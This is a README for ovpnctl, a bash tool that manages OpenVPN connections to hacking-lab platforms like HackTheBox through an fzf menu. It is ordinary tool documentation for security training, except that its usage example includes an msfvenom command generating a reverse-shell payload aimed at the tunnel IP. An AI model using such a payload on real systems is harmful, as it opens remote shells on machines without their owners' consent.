# ovpnctl

Connect to your `.ovpn` profiles through an `fzf` menu, with openvpn running in
the background and only one tunnel at a time. Built for labs like HackTheBox,
TryHackMe or Hack Smarter, but it works with any `.ovpn` file.

```
$ vpn add                      # imports the .ovpn files in ~/Downloads into ~/VPNs/<platform>/
+ HTB/machines_us-4.ovpn
+ HTB/machines_us-2-tcp.ovpn

$ vpn us-4
Conectando a machines_us-4.ovpn…
Conectado: machines_us-4.ovpn → 10.10.14.7 (IP copiada)

$ msfvenom -p linux/x64/shell_reverse_tcp LHOST=$(vpn ip) LPORT=443 -f elf -o shell

$ vpn status
● Conectado   machines_us-4.ovpn (HTB)
  IP          10.10.14.7
  PID         48213
  Tiempo      00:12:41

$ vpn off
Desconectado (machines_us-4.ovpn)
```

> The tool's own messages are in Spanish.

## Why

`sudo openvpn profile.ovpn` ties up a terminal and doesn't tell you whether the
tunnel is still up. `vpn` starts it in the background, waits until the
interface has an IP, and tells you what went wrong when something fails (bad
credentials, revoked certificate, blocked UDP…). It also stops any previous
VPN, so you never end up with two tunnels open.

## Usage

| Command | What it does |
|---|---|
| `vpn` | `fzf` menu with your profiles in `~/VPNs` (showing server, protocol and certificate dates), then connects. |
| `vpn <text>` | Menu pre-filtered by name or folder. If there is only one match (e.g. `vpn thm`), it connects right away. |
| `vpn .` | Uses the `.ovpn` files in the current directory instead of the library. |
| `vpn <file>` | Connects to that `.ovpn`. |
| `vpn r` | Reconnects to the last profile used. |
| `vpn off` | Stops the VPN. |
| `vpn status` | Profile, IP, PID and connection time. Exits with 0 if a tunnel is up. |
| `vpn ip` | Just the tunnel IP, for use in commands: `LHOST=$(vpn ip)`. |
| `vpn log [-f]` | openvpn log (`-f` to follow it). |
| `vpn add [files…] [FOLDER]` | Imports profiles into the library (see below). With no files, imports the ones in `~/Downloads`. |
| `vpn deps [-y]` | Checks the dependencies and installs the missing ones. |

### The library: `~/VPNs`

Your profiles live in `~/VPNs/<PLATFORM>/`, for example `~/VPNs/HTB/` and
`~/VPNs/THM/`. `vpn` only looks there, so a random `.ovpn` in whatever directory
you are in (say, a box's `loot/` folder) never gets mixed up with yours.

`vpn add` keeps it organized for you:

- **Folder:** learned from your library. If you already have profiles for that server in `HSM/`, new ones go to `HSM/`. Otherwise it recognizes `hackthebox` → `HTB` and `tryhackme` → `THM`. If neither applies, it asks you for the folder: `vpn add profile.ovpn LAB`.
- **Name:** strips the ` (1)` your browser adds, and appends `-tcp` to TCP profiles (`machines_us-2(1).ovpn` → `machines_us-2-tcp.ovpn`).
- **Duplicates:** if you already had the exact same file, it deletes the copy. If you had a different one with the same name (you regenerated it on the website), the newest one wins, based on the certificate's issue date.
- Profiles are moved with `600` permissions. If it renames the profile you were using, `vpn r` keeps working.

### When something fails

- **Certificate expired or not valid yet:** it doesn't try to connect, and tells you why.
- **`AUTH_FAILED`:** username or password rejected.
- **Certificate rejected by the server:** the profile was revoked or regenerated; download a new one and import it with `vpn add`.
- **Server not responding:** if you have the TCP variant of the same server, it suggests it (`vpn machines_us-2-tcp`), in case the network blocks UDP.
- **Ctrl+C** while waiting for the connection cancels it and doesn't leave openvpn running.

When connecting, it stops the previous openvpn, even one you started by hand
with `sudo openvpn`. It never touches openvpn running inside containers (Docker,
Podman, LXC, k8s) or as a systemd service.

## Installation

```bash
git clone https://github.com/b4rp/ovpnctl.git
cd ovpnctl
./install.sh
```

`install.sh` checks the dependencies and offers to install any that are missing
(with pacman, apt, dnf, zypper or apk). Then it links `vpn` into `~/.local/bin`
and creates `~/VPNs`. Use `-y` to install without asking.

Dependencies: `bash` 5, `openvpn`, `fzf`, `sudo`, `iproute2` (`ip`), `procps`
(`pgrep`), `util-linux` (`flock`). Optional: `openssl` (certificate dates) and
`xclip` or `wl-clipboard` (copying the IP).

Then download your `.ovpn` files and run `vpn add`.

## Polybar integration (optional)

If the profile is in an `HTB/` or `THM/` folder, `vpn` writes `htb` or `thm` to
`~/.cache/vpn_platform` and sends `USR1` to the process whose PID is in
`$XDG_RUNTIME_DIR/ipinfo-vpn.pid`, but only if that process is a script named
`IpInfo`. That way a polybar module can switch its logo and color instantly.
If you don't use any of this, nothing happens.

## Configuration

Everything can be changed with environment variables:

| Variable | Default | Purpose |
|---|---|---|
| `VPN_ROOT` | `~/VPNs` | The profile library. |
| `VPN_DOWNLOADS` | `~/Downloads` | Where `vpn add` imports from when given no files. |
| `VPN_TIMEOUT` | `20` | Seconds to wait when connecting. |
| `VPN_CLIPBOARD` | `1` | `0` to stop copying the IP to the clipboard on connect. |
| `VPN_SUDO` | `sudo` (empty if you are root) | Prefix for privileged commands. |
| `VPN_OPENVPN` | `openvpn` | openvpn binary. |
| `VPN_PM` | auto-detected | Package manager for `vpn deps` (`pacman`, `apt-get`, `dnf`, `zypper`, `apk`). |
| `VPN_STATE_DIR` | `$XDG_RUNTIME_DIR/vpn` | PID, log and state of the current connection. |
| `VPN_CACHE_DIR` | `~/.cache/vpn` | Last profile used (for `vpn r`). |
| `VPN_PLATFORM_FILE` | `~/.cache/vpn_platform` | Platform file for polybar. |
| `VPN_IPINFO_PIDFILE` | `$XDG_RUNTIME_DIR/ipinfo-vpn.pid` | PID to notify with `USR1`. |
| `VPN_CGROUP_SKIP` | `docker\|containerd\|libpod\|lxc\|kubepods\|machine\.slice\|system\.slice` | openvpn processes in these cgroups are never stopped. |

## Tests

```bash
bash tests/test_vpn.sh              # all
bash tests/test_vpn.sh test_off     # just one
```

They use test doubles for `openvpn`, `ip`, `fzf`, `xclip`, `sudo` and the
package managers (in `tests/fakebin/`). They need neither root nor network
access, and never touch a real openvpn.

## Security

- Never commit your `.ovpn` files to any repo: they contain your private key. This repo's `.gitignore` blocks them.
- I don't recommend a `NOPASSWD` sudo rule for `openvpn`: an `.ovpn` file can run scripts as root.

## License

[MIT](LICENSE)
